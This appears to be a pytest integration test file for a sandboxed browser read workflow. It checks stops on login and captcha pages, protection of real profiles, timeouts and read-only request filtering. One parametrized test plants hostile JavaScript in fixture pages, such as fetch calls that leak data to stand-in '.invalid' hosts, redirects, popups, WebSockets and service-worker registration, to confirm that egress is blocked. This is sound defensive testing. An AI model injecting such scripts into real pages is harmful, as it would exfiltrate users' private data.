"""Hostile fixture HTML cannot widen a named read workflow."""

from __future__ import annotations

from datetime import UTC, datetime
from pathlib import Path

import anyio
import pytest
from playwright.async_api import Error, Locator
from tests.integration.workflow_support import describe_read

from pa.core.clock import VirtualClock
from pa.core.models import BrowserStop
from pa.core.results import PaError

T0 = datetime(2026, 10, 24, 10, tzinfo=UTC)
EDGE = Path(r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe")
EDGE_AVAILABLE = EDGE.exists()


@pytest.mark.anyio
@pytest.mark.parametrize(
    ("html", "stop"),
    [
        ('<form data-testid="login"><input type="password"></form>', BrowserStop.LOGIN_REQUIRED),
        ('<div data-testid="captcha">Synthetic challenge</div>', BrowserStop.CAPTCHA),
        ("<main>Unexpected layout</main>", BrowserStop.LAYOUT_CHANGED),
    ],
)
async def test_boundary_markers_stop_instead_of_returning_data(
    tmp_path: Path,
    html: str,
    stop: BrowserStop,
) -> None:
    from pa.browser.driver import FixtureBrowser

    if not EDGE_AVAILABLE:
        pytest.skip("installed Edge required")
    async with FixtureBrowser(tmp_path / "profile", VirtualClock(T0), fixture_html=html) as browser:
        result = await browser.read_leho()
    assert result.stop is stop and not result.items, describe_read(result, browser)


@pytest.mark.anyio
async def test_existing_nonfixture_profile_is_never_opened_or_modified(tmp_path: Path) -> None:
    from pa.browser.driver import FixtureBrowser

    folder = tmp_path / "real-profile"
    folder.mkdir()
    marker = folder / "private-session"
    marker.write_bytes(b"unchanged")
    with pytest.raises(PaError):
        async with FixtureBrowser(folder, VirtualClock(T0)) as browser:
            await browser.read_leho()
    assert marker.read_bytes() == b"unchanged" and list(folder.iterdir()) == [marker]


@pytest.mark.anyio
@pytest.mark.parametrize(
    "script",
    [
        "fetch('https://leho.fixture.invalid/courses?exfil=private')",
        "fetch('https://untrusted.invalid/leak')",
        "fetch('http://127.0.0.1:9462/private')",
        "location.replace('https://untrusted.invalid/redirect')",
        "window.open('https://untrusted.invalid/popup')",
        "new WebSocket('wss://untrusted.invalid/socket')",
        "navigator.serviceWorker.register('/service-worker.js')",
        "document.querySelector('a').click()",
        "document.body.appendChild(Object.assign(document.createElement('iframe'), "
        "{src:'https://leho.fixture.invalid/courses'}))",
    ],
)
async def test_real_browser_blocks_egress_navigation_and_download_paths(
    tmp_path: Path,
    script: str,
) -> None:
    from pa.browser.driver import FixtureBrowser

    if not EDGE_AVAILABLE:
        pytest.skip("installed Edge required")
    html = (
        '<main data-testid="leho-items"><p>Hostile synthetic page</p></main>'
        '<a download="fixture.txt" href="https://leho.fixture.invalid/download">download</a>'
        f"<script>{script}</script>"
    )
    async with FixtureBrowser(tmp_path / "profile", VirtualClock(T0), fixture_html=html) as browser:
        result = await browser.read_leho()
        # The hostile script's popup/WebSocket/service-worker attempt is asynchronous and can be
        # observed just after the read returns on a slow runner (hosted Windows CI, 26 Oct):
        # wait a bounded time for the real event instead of racing it. Nothing is inferred.
        for _ in range(50):
            if browser.boundary_events:
                break
            await anyio.sleep(0.1)
        audit = browser.boundary_events
    assert result.stop is not BrowserStop.COMPLETED and not result.items
    assert audit, "actual boundary activity must be observed, not inferred from settings"


@pytest.mark.anyio
async def test_huge_snapshot_stops_at_the_budget_boundary(tmp_path: Path) -> None:
    from pa.browser.driver import FixtureBrowser

    if not EDGE_AVAILABLE:
        pytest.skip("installed Edge required")
    html = '<main data-testid="leho-items"><p>' + "synthetic " * 2000 + "</p></main>"
    async with FixtureBrowser(tmp_path / "profile", VirtualClock(T0), fixture_html=html) as browser:
        result = await browser.read_leho()
    assert result.stop is BrowserStop.STEP_LIMIT and not result.snapshot, describe_read(
        result, browser
    )


def test_live_browser_smoke_reports_the_exact_blocked_operation() -> None:
    from pa.browser.driver import live_smoke_status

    result = live_smoke_status(VirtualClock(T0))
    assert result.stop is BrowserStop.SOURCE_UNAVAILABLE
    assert "live" in result.explanation.lower() and "egress" in result.explanation.lower()


@pytest.mark.anyio
async def test_accessibility_failure_uses_a_screenshot_checkpoint_then_stops(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from pa.browser.driver import FixtureBrowser

    if not EDGE_AVAILABLE:
        pytest.skip("installed Edge required")

    async def unavailable(*args: object, **kwargs: object) -> str:
        raise Error("synthetic accessibility unavailable")

    monkeypatch.setattr(Locator, "aria_snapshot", unavailable)
    async with FixtureBrowser(tmp_path / "profile", VirtualClock(T0)) as browser:
        result = await browser.read_leho()
    assert result.stop is BrowserStop.LAYOUT_CHANGED and not result.items, describe_read(
        result, browser
    )
    assert "screenshot" in result.explanation.lower()


@pytest.mark.anyio
async def test_a_failed_screenshot_checkpoint_still_stops_as_a_checkpoint(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """The screenshot step times out on a loaded machine (1 s budget): same stop and reason, not
    the generic validation failure that made the test above flaky."""
    from playwright.async_api import Page

    from pa.browser.driver import FixtureBrowser

    if not EDGE_AVAILABLE:
        pytest.skip("installed Edge required")

    async def unavailable(*args: object, **kwargs: object) -> str:
        raise Error("synthetic unavailable")

    monkeypatch.setattr(Locator, "aria_snapshot", unavailable)
    monkeypatch.setattr(Page, "screenshot", unavailable)
    async with FixtureBrowser(tmp_path / "profile", VirtualClock(T0)) as browser:
        result = await browser.read_leho()
    assert result.stop is BrowserStop.LAYOUT_CHANGED and not result.items
    assert "screenshot" in result.explanation.lower()


@pytest.mark.anyio
async def test_workflow_time_cap_ends_a_stalled_browser_read(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from anyio import sleep

    from pa.browser import driver

    async def stalled(*args: object, **kwargs: object) -> None:
        await sleep(10)

    monkeypatch.setattr(driver, "_ACTIVE_TIMEOUT_SECONDS", 0.01)
    monkeypatch.setattr(driver.FixtureBrowser, "_read_page", stalled)
    async with driver.FixtureBrowser(tmp_path / "profile", VirtualClock(T0)) as browser:
        result = await browser.read_leho()
    assert result.stop is BrowserStop.STEP_LIMIT and not result.items


class _FakeRequest:
    def __init__(self, url: str, method: str, *, main: bool = False) -> None:
        self.url, self.method, self._main = url, method, main
        self.frame = type("Frame", (), {"parent_frame": None if main else object()})()

    def is_navigation_request(self) -> bool:
        return self._main


class _FakeRoute:
    def __init__(self, request: _FakeRequest) -> None:
        self.request = request
        self.done: str | None = None

    async def continue_(self) -> None:
        self.done = "continue"

    async def abort(self, _reason: str) -> None:
        self.done = "abort"


@pytest.mark.anyio
@pytest.mark.parametrize(
    ("method", "main", "outcome"),
    [
        ("GET", False, "continue"),
        ("HEAD", False, "continue"),
        ("POST", False, "abort"),  # SEC-250 F2: a script subrequest may not write either
        ("PUT", False, "abort"),
        ("DELETE", False, "abort"),
        ("POST", True, "abort"),
    ],
)
async def test_live_browser_lets_only_read_requests_through(
    tmp_path: Path, method: str, main: bool, outcome: str
) -> None:
    from pa.browser.driver import LiveBrowser

    browser = LiveBrowser(tmp_path / "p", VirtualClock(T0), site_id="s")
    browser._approved_hosts = frozenset({"site.example.test"})
    route = _FakeRoute(_FakeRequest("https://site.example.test/a", method, main=main))
    await browser._route(route)  # type: ignore[arg-type]  # duck-typed Playwright route
    assert route.done == outcome
